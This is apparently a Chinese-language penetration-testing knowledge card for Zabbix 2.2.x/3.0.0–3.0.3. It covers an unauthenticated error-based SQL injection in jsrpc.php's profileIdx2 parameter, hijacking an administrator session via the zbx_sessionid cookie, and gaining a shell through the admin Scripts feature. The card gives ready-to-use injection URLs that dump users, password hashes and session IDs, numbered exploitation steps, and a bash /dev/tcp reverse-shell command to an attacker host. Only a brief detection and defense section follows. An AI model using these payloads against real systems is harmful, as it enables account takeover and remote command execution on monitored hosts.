---
id: web-generic-sqli-zabbix-jsrpc-profileidx2-session-script-getshell
title: Zabbix 2.2.x/3.0.0–3.0.3 jsrpc.php profileIdx2 报错注入：读 users/sessions 表取 zbx_sessionid，Cookie 伪造进后台用 Script 反弹 shell
type: scenario
domain: web
path: web/generic/sqli
technique: zabbix-jsrpc-profileidx2-error-injection-session-script-rce
tags:
- web
- zabbix
- sql-injection
- error-based
- session-hijack
- cookie
- rce
- getshell
cve: []
affected_versions: Zabbix 2.2.x、3.0.0–3.0.3（原文标记）
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1239
  verified_at: '2026-12-14T09:53:30+08:00'
  notes: 已对照原文与图01-10核对：profileIdx2=2'3297 报 You have an error in your SQL syntax（图01）；报错注入读 users.name=Zabbix（图02）、users.passwd=5fce1b3e34b520afeffb37ce08c7cd66（图03）、sessions.sessionid=bd8f1e6251f58f194ce250fe7feb1654（图04）；setup.php guest 拒绝（图05）、替换 zbx_sessionid 后进入安装页/后台（图06/07）；Scripts 新建 shell（Execute on Zabbix agent，bash -i >& /dev/tcp/192.168.10.132/2333 0>&1）（图08）、Latest data 触发（图09）、nc 收到 whoami=zabbix、目标 IP 192.168.10.131 的 shell（图10）。affected_versions Zabbix 2.2.x、3.0.0–3.0.3 为原文明确标记；原文未写 CVE 编号，cve 留空正确。EnableRemoteCommands=1 前提与原文一致。未验证点：未在本机复跑；原文环境文字写攻击机 win7/靶机 .131，但截图实际为 parrot .132 发起，卡内按截图命令保留。dedup 与 Zabbix 后台 Script/item key/CSRF 等为不同入口，非同链。
url: /docs/web/generic/sqli/web-generic-sqli-zabbix-jsrpc-profileidx2-session-script-getshell/
draft: false
kb_aliases:
- Zabbix jsrpc.php SQL 注入
- profileIdx2 注入
- zbx_sessionid 伪造
- Zabbix 后台 Script getshell
- Zabbix 会话窃取
- zabbix.sessions 读会话
---

## 一句话结论

Zabbix 2.2.x/3.0.0–3.0.3 的 `jsrpc.php` 在 `screen.get` 方法里把 `profileIdx2` 直接拼进 SQL，未登录即可用 `floor(rand(0)*2)` 报错注入读出 `zabbix.users` 的 name/passwd 与 `zabbix.sessions` 的 sessionid；把 sessionid 写入 `zbx_sessionid` Cookie 即可以 administrator 身份进入后台，再用 Administration→Scripts 在目标主机（Zabbix agent）上执行命令，拿到 zabbix 用户权限的 shell。

## 原理

- **未授权 SQL 注入**：`jsrpc.php` 的 `screen.get` 方法把请求参数 `profileIdx2` 拼接进 `INSERT INTO profiles ... VALUES (...)` 语句（报错信息里可直接看到该 INSERT），未做参数化；构造 `2'3297` 之类的值即触发 SQL 语法错误。
- **报错注入取数**：用 `floor(rand(0)*2)` 与 `group by` 制造主键重复错误，把 `concat(0x7e, 目标字段, 0x7e)` 带进 `Duplicate entry` 报错回显，从而逐条读出用户名、口令哈希与会话 ID。
- **会话即凭证**：Zabbix 用 `zbx_sessionid` Cookie 标识登录会话，`zabbix.sessions` 表保存 sessionid 与用户映射；拿到 administrator 的 sessionid 后直接替换 Cookie 即通过认证，无需知道口令（口令 MD5 能解则更好，解不出不影响）。
- **后台命令执行**：Zabbix 后台 Administration→Scripts 允许对指定主机执行命令；命令由 Zabbix server 下发给目标机的 Zabbix agent，agent 以自身运行用户（通常为 zabbix）执行，因此等于在目标主机上以 zabbix 权限执行任意命令。
- **为什么能成链**：同一个产品内同时存在「未授权 SQLi」「会话 ID 即可作为 bearer 凭证」「管理员内置命令执行功能」三个面，SQLi 读会话表把前两者串起来，最终落到主机命令执行。
- **前提**：agent 需允许远程命令（`EnableRemoteCommands=1`），否则执行脚本报 `Remote commands are not enabled`。

## 触发条件

- Zabbix 版本在受影响区间（2.2.x 或 3.0.0–3.0.3），`jsrpc.php` 可访问。
- 数据库账号对 `zabbix` 库有读权限（默认部署满足）。
- 目标主机运行 Zabbix agent，且允许远程命令（或脚本配置为 Execute on Zabbix server 且 server 侧可执行）。
- 攻击者能访问 Web 端口并发送任意请求。

## 利用步骤

1. 探测注入：访问 `/jsrpc.php?sid=<任意>&type=9&method=screen.get&...&profileIdx2=2'3297&...`，响应中出现 `You have an error in your SQL syntax` 即存在漏洞。
2. 报错注入读用户名：`profileIdx2=profileldx2=(select 1 from (select count(*),concat((select(select concat(cast(concat(0x7e,name,0x7e) as char),0x7e)) from zabbix.users LIMIT 0,1),floor(rand(0)*2))x from information_schema.tables group by x)a)`，从 Duplicate entry 中取 `~Zabbix~`。
3. 同法把 `name` 换成 `passwd` 读出口令 MD5、换成 `from zabbix.sessions` 的 `sessionid` 读出会话 ID。
4. 把 sessionid 写入 Cookie `zbx_sessionid`（可先访问 `/zabbix/setup.php` 验证，guest 权限会被拒；替换后安装页/后台可进）。
5. 后台 Administration→Scripts 新建 Script：Type=Script，Execute on=Zabbix agent，Commands 填反弹命令（如 `bash -i >& /dev/tcp/<攻击机>/<端口> 0>&1`）。
6. 在 Latest data 选中目标主机，从 Scripts 菜单执行该脚本触发；攻击机 nc 监听收到 zabbix 用户 shell。
7. 若报 `Remote commands are not enabled`，在目标 `zabbix_agentd.conf` 加 `EnableRemoteCommands = 1` 并重启 agent（需已有写权限）。

## PoC

探测：

```text
/zabbix/jsrpc.php?sid=0bcd4ade648214dc&type=9&method=screen.get&mode=2&pageFile=history.php&profileIdx=web.item.graph&profileIdx2=2'3297&updateProfile=true&resourcetype=17&itemids[23297]=23297&action=showlatest
```

读 sessionid（把 users.name/passwd 按同结构替换即可）：

```text
/zabbix/jsrpc.php?sid=0bcd4ade648214dc&type=9&method=screen.get&mode=2&pageFile=history.php&profileIdx=web.item.graph&profileIdx2=profileldx2=(select%201%20from%20(select%20count(*),concat((select(select%20concat(cast(concat(0x7e,sessionid,0x7e)%20as%20char),0x7e))%20from%20zabbix.sessions%20LIMIT%200,1),floor(rand(0)*2))x%20from%20information_schema.tables%20group%20by%20x)a)&updateProfile=true&resourcetype=17
```

后台脚本命令：

```text
bash -i >& /dev/tcp/192.168.10.132/2333 0>&1
```

说明：原文在 CentOS 6.5 + Zabbix 3.0 环境实测——注入回显 `~Zabbix~`、会话 ID `bd8f1e...`、替换 `zbx_sessionid` 后进入后台并以 administrator 执行 Script，nc 收到 `whoami` 为 `zabbix`、`ifconfig` 显示目标 IP；未在本机复跑。

## 变体与关联

- 变体：口令 MD5 可直接离线破解时，用 admin 口令正常登录后台，跳过会话伪造。
- 变体：默认口令 `Admin/zabbix` 弱口令可直接登录（原文建议先试弱口令）。
- 关联：[[pentest-initial-access-zabbix-cve-2020-11800-trapper-ipv6-command-injection]]——Zabbix 另一条命令注入入口（trapper 10051）。
- 关联：[[web-csrf-zabbix-cve-2021-27927-authentication-update-ldap-admin-takeover-rce]]——Zabbix 后台 CSRF 篡改认证配置接管的另一条链。
- 关联：[[web-generic-sqli-mysql-exp-error-injection-dump]]——MySQL 报错注入取数的通用手法。
- 边界：升级到修复版本、禁用 guest、数据库账号最小权限、agent 关闭 EnableRemoteCommands、Scripts 功能被限制时失效。

## 检测与防御

- 检测：`jsrpc.php` 请求的 `profileIdx2` 出现引号、`select`、`floor(rand`、`information_schema` 等注入特征；响应出现 SQL 语法错误或 `Duplicate entry`。
- 检测：同一 `zbx_sessionid` 在异常 IP/UA 上使用、登录后会话 ID 未轮换；后台新建 Script 并下发到 agent 的远程命令行为；agent 日志出现未知命令执行。
- 防御：升级 Zabbix 到修复版本；禁用 guest 账号；数据库账号最小权限、Web 与 DB 分离；保持 `EnableRemoteCommands=0`；对后台 Scripts 功能做审批与最小化授权；WAF 拦截 jsrpc 注入特征。
